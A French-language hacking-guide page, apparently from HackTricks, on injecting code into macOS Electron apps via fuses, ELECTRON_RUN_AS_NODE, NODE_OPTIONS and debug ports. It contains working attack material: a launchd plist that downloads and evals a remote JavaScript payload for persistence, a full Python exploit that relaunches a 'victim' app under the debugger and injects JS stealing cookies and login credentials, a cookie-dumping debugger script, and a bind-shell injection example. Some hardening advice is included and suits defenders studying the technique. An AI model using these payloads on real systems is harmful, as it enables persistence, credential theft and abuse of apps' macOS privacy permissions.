# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Injection dans les applications Electron sous macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Si vous ne savez pas ce qu’est Electron, vous trouverez [**beaucoup d’informations ici**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Mais pour l’instant, sachez simplement qu’Electron exécute **Node**.\
Et Node possède des **paramètres** et des **variables d’environnement** qui peuvent être utilisés pour **lui faire exécuter un autre code** en plus du fichier indiqué.

Pour connaître les prérequis d’écriture locale multiplateforme et les chemins des instantanés ASAR/V8, consultez [Injection de code local et altération des instantanés dans Electron](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Fusibles Electron

[**Fusibles Electron**](https://www.electronjs.org/docs/latest/tutorial/fuses) sont des paramètres de compilation intégrés au binaire Electron. Ils contrôlent les fonctionnalités d’exécution facultatives et le chargement du code de l’application. Leur protection dépend de la configuration de l’application empaquetée.<sup>[[1]](#references)</sup>

- **`RunAsNode`** : s’il est désactivé, il empêche l’utilisation de la variable d’environnement **`ELECTRON_RUN_AS_NODE`** pour injecter du code.
- **`EnableNodeCliInspectArguments`** : s’il est désactivé, les paramètres tels que `--inspect` et `--inspect-brk` ne sont pas pris en compte. Cela empêche cette méthode d’injection de code.
- **`EnableEmbeddedAsarIntegrityValidation`** : active la **validation à l’exécution d’Electron** de `app.asar`, et non une vérification de la signature macOS de l’archive. Electron vérifie son en-tête par rapport au hachage fourni lors de l’empaquetage et s’arrête si le hachage attendu est manquant ou ne correspond pas.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`** : limite la résolution du point d’entrée de l’application à **`app.asar`**, en supprimant les solutions de repli **`app`** et **`default_app.asar`** . Combinée à l’intégrité ASAR, cette mesure protège le chemin de recherche du code de l’application. Elle ne garantit pas la protection de tous les mécanismes de chargement de code à l’exécution.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`** : s’il est activé, le processus du navigateur utilise le fichier nommé `browser_v8_context_snapshot.bin` pour son instantané V8.

Un autre fusible intéressant qui n’empêche pas l’injection de code est :

- **EnableCookieEncryption** : s’il est activé, le stockage des cookies sur le disque est chiffré à l’aide des clés cryptographiques du système d’exploitation.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Vérification des fusibles Electron

Vous pouvez **vérifier ces indicateurs** depuis une application avec :

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Modification des fusibles Electron

Comme l’indiquent les [**documents**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), la configuration des **fusibles Electron** se trouve dans le **binaire Electron** , qui contient quelque part la chaîne **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

Dans les applications macOS, cela se trouve généralement dans `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Vous pouvez charger ce fichier dans [https://hexed.it/](https://hexed.it/) et rechercher la chaîne précédente. Après cette chaîne, vous pouvez voir en ASCII un nombre « 0 » ou « 1 » indiquant si chaque fusible est désactivé ou activé. Il suffit de modifier le code hexadécimal (`0x30` correspond à `0` et `0x31` à `1`) pour **modifier les valeurs des fusibles**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Notez que si vous essayez de **remplacer** le **binaire `Electron Framework`** à l’intérieur d’une application par une version comportant ces octets modifiés, l’application ne fonctionnera pas.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Exécution de code à distance en ajoutant du code aux applications Electron

Une application Electron peut utiliser des **fichiers JS/HTML externes** ; un attaquant pourrait donc injecter du code dans ces fichiers, dont la signature ne sera pas vérifiée, et exécuter du code arbitraire dans le contexte de l’application.

> [!CAUTION]
> Cependant, il existe actuellement 2 limitations :
>
> - L’autorisation **`kTCCServiceSystemPolicyAppBundles`** est **nécessaire** pour modifier une application ; par défaut, cela n’est donc plus possible.
> - **`EnableEmbeddedAsarIntegrityValidation`** et **`OnlyLoadAppFromAsar`** sont des paramètres du **binaire Electron**, et non des propriétés de l’archive ASAR. Les deux sont **désactivés par défaut** dans Electron. L’éditeur de l’application doit les activer lors de la création du paquet ; vérifiez la version réellement compilée au lieu de supposer qu’ils sont activés.<sup>[[1]](#references)</sup>
>
> ce qui rend cette voie d’attaque plus compliquée (voire impossible).

Notez qu’il est possible de contourner l’exigence de l’autorisation **`kTCCServiceSystemPolicyAppBundles`** en copiant l’application dans un autre répertoire (comme **`/tmp`**), en renommant le dossier **`app.app/Contents`** en **`app.app/NotCon`**, en **modifiant** le fichier **asar** avec votre code **malveillant** , en le renommant **`app.app/Contents`** et en l’exécutant.<sup>[[5]](#references)</sup>

Vous pouvez extraire le code du fichier asar avec :

```bash
npx asar extract app.asar app-decomp
```

Puis le reconditionner après l’avoir modifié avec :

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>Exécution de code à distance avec ELECTRON_RUN_AS_NODE

Selon [**la documentation**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), si cette variable d’environnement est définie, le processus démarre comme un processus Node.js normal.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Si le fusible **`RunAsNode`** est désactivé, la variable d’environnement **`ELECTRON_RUN_AS_NODE`** sera ignorée, et cela ne fonctionnera pas.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Injection via le plist de l’application

Comme [**proposé ici**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), vous pouvez exploiter cette variable d’environnement dans un fichier plist pour assurer la persistance :<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>Exécution de code à distance avec `NODE_OPTIONS`

Vous pouvez enregistrer la charge utile dans un autre fichier et l’exécuter :

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Si le fusible **`EnableNodeOptionsEnvironmentVariable`** est **désactivé**, l’application **ignorera** la variable d’environnement **NODE_OPTIONS** au démarrage, sauf si la variable d’environnement **`ELECTRON_RUN_AS_NODE`** est définie, laquelle sera également **ignorée** si le fusible **`RunAsNode`** est désactivé.
>
> Si vous ne définissez pas **`ELECTRON_RUN_AS_NODE`** , vous obtiendrez l’**erreur** suivante : `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Injection via le plist de l’application

Vous pourriez exploiter cette variable d’environnement dans un plist pour assurer la persistance en ajoutant ces clés :

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>Exécution de code à distance par inspection

D’après [**ceci**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), si vous exécutez une application Electron avec des indicateurs tels que **`--inspect`**, **`--inspect-brk`** et **`--remote-debugging-port`**, un **port de débogage sera ouvert** , auquel vous pourrez vous connecter (par exemple depuis Chrome, à l’adresse `chrome://inspect`), et vous pourrez **y injecter du code** ou même lancer de nouveaux processus.<sup>[[7]](#references)</sup>\
Par exemple :

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

Dans [**cet article de blog**](https://hackerone.com/reports/1274695), cette fonctionnalité de débogage est exploitée pour faire en sorte que Chrome sans interface graphique **télécharge des fichiers arbitraires à des emplacements arbitraires**.<sup>[[8]](#references)</sup>

> [!TIP]
> Si une application dispose d’une méthode personnalisée pour vérifier si des variables d’environnement ou des paramètres tels que `--inspect` sont définis, vous pouvez essayer de la **contourner** pendant l’exécution à l’aide de l’argument `--inspect-brk`, qui **interrompra l’exécution** au démarrage de l’application et permettra d’effectuer un contournement (par exemple, en écrasant les arguments ou les variables d’environnement du processus en cours).

Ce qui suit est un exploit qui, en surveillant l’application et en l’exécutant avec le paramètre `--inspect-brk`, permettait de contourner la protection personnalisée qu’elle utilisait (en écrasant les paramètres du processus pour supprimer `--inspect-brk`), puis d’injecter une charge utile JS afin d’extraire les cookies et les identifiants de l’application :

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Si le fusible **`EnableNodeCliInspectArguments`** est désactivé, l’application **ignore les paramètres de Node** (tels que `--inspect`) au démarrage, sauf si la variable d’environnement **`ELECTRON_RUN_AS_NODE`** est définie, variable qui sera également **ignorée** si le fusible **`RunAsNode`** est désactivé.
>
> Toutefois, vous pouvez toujours utiliser le **paramètre Electron `--remote-debugging-port=9229`** , mais la charge utile précédente ne fonctionnera pas pour lancer d’autres processus.

Avec le paramètre **`--remote-debugging-port=9222`** , il est possible de dérober certaines informations de l’application Electron, comme l’**historique** (à l’aide de commandes GET) ou les **cookies** du navigateur (puisqu’ils sont **déchiffrés** dans le navigateur et qu’un **point de terminaison JSON** permet de les récupérer).

Vous pouvez apprendre à faire cela [**ici**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) et [**ici**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), et utiliser l’outil automatique [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) ou un script simple comme :<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Injection via le plist de l’application

Vous pourriez exploiter cette variable d’environnement dans un plist pour assurer la persistance en ajoutant ces clés :

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Contourner TCC en exploitant d’anciennes versions

> [!TIP]
> Le démon TCC de macOS ne vérifie pas la version exécutée de l’application. Ainsi, si vous **ne pouvez pas injecter de code dans une application Electron** avec l’une des techniques précédentes, vous pouvez télécharger une ancienne version de l’application et y injecter du code, car elle conservera les privilèges TCC (sauf si le cache de confiance l’en empêche).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Exécuter du code non-JS

Les techniques précédentes vous permettront d’exécuter du **code JS dans le processus de l’application Electron**. Cependant, n’oubliez pas que les **processus enfants s’exécutent dans le même profil de bac à sable** que l’application parente et **héritent de ses autorisations TCC**.\
Par conséquent, si vous souhaitez détourner des droits d’accès pour accéder, par exemple, à la caméra ou au microphone, vous pouvez simplement **lancer un autre binaire depuis le processus**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Vulnérabilités notables d’Electron sur macOS (2023-2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Contournement de l’intégrité d’ASAR

Electron ≤22.3.23 et diverses préversions des versions 23 à 27 permettaient à un attaquant disposant d’un accès en écriture au dossier `.app/Contents/Resources` de contourner les fusibles `embeddedAsarIntegrityValidation` **et** `onlyLoadAppFromAsar`. Le bogue était dû à une *confusion sur le type de fichier* dans le vérificateur d’intégrité, qui permettait de charger un **répertoire conçu à cet effet et nommé `app.asar`** à la place de l’archive validée. Ainsi, tout code JavaScript placé dans ce répertoire était exécuté au démarrage de l’application. Même les éditeurs qui avaient suivi les recommandations de renforcement de la sécurité et activé les deux fusibles restaient donc vulnérables sur macOS.<sup>[[3]](#references)</sup>

Versions d’Electron corrigées : **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** et **27.0.0-alpha.7**. Les attaquants qui découvrent une application exécutant une version antérieure peuvent remplacer `Contents/Resources/app.asar` par leur propre répertoire afin d’exécuter du code avec les droits TCC de l’application.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Groupe de CVE « RunAsNode » / « enableNodeCliInspectArguments » de 2024

En janvier 2024, une série de CVE (CVE-2024-23738 à CVE-2024-23743) a révélé que de nombreuses applications Electron étaient distribuées avec les fusibles **RunAsNode** et **EnableNodeCliInspectArguments** toujours activés. Un attaquant local peut donc relancer le programme avec la variable d’environnement `ELECTRON_RUN_AS_NODE=1` ou des options telles que `--inspect-brk` pour le transformer en processus Node.js *générique* et hériter de toutes les autorisations de bac à sable et TCC de l’application.<sup>[[4]](#references)</sup>

Bien que l’équipe Electron ait contesté la gravité « critique » et fait remarquer qu’un attaquant doit déjà pouvoir exécuter du code localement, le problème reste utile après l’exploitation, car il transforme tout bundle Electron vulnérable en binaire *tirant parti des ressources déjà présentes sur le système* , capable par exemple de lire les contacts, les photos ou d’autres ressources sensibles auxquelles l’application de bureau avait déjà obtenu l’accès.<sup>[[4]](#references)</sup>

Recommandations de sécurité des responsables d’Electron :<sup>[[4]](#references)</sup>

* Désactivez les fusibles `RunAsNode` et `EnableNodeCliInspectArguments` dans les versions de production.
* Si votre application a légitimement besoin d’un processus auxiliaire Node.js, utilisez la nouvelle API **UtilityProcess** au lieu de réactiver ces fusibles. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Injection automatique

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

L’outil [**electroniz3r**](https://github.com/r3ggi/electroniz3r) permet facilement de **repérer les applications Electron vulnérables** installées et d’y injecter du code. Cet outil tente d’utiliser la technique **`--inspect`** :<sup>[[5]](#references)</sup>

Vous devez le compiler vous-même et pouvez l’utiliser ainsi :

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki a été conçu pour installer une porte dérobée dans les applications Electron en remplaçant leurs fichiers JavaScript par les fichiers JavaScript de commande et de contrôle de Loki.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Fusibles Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Injection macOS via des frameworks tiers - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Contournement de l’intégrité ASAR via une confusion de type de fichier (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Déclaration concernant les CVE « runAsNode » - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - ELECTRONiser la confidentialité de macOS - une nouvelle arme dans l’arsenal de votre équipe rouge - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Variables d’environnement | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Pourquoi les applications Electron ne peuvent pas conserver vos secrets de manière confidentielle : option --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Rapport HackerOne n° 1274695 - Le débogage d’Electron exploité pour télécharger des fichiers arbitraires](https://hackerone.com/reports/1274695)
- [9] [La main dans le pot à cookies : extraction des cookies avec le port de débogage à distance de Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Déboguer les échecs d’extraction des cookies avec le débogueur à distance de Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Intégrité ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
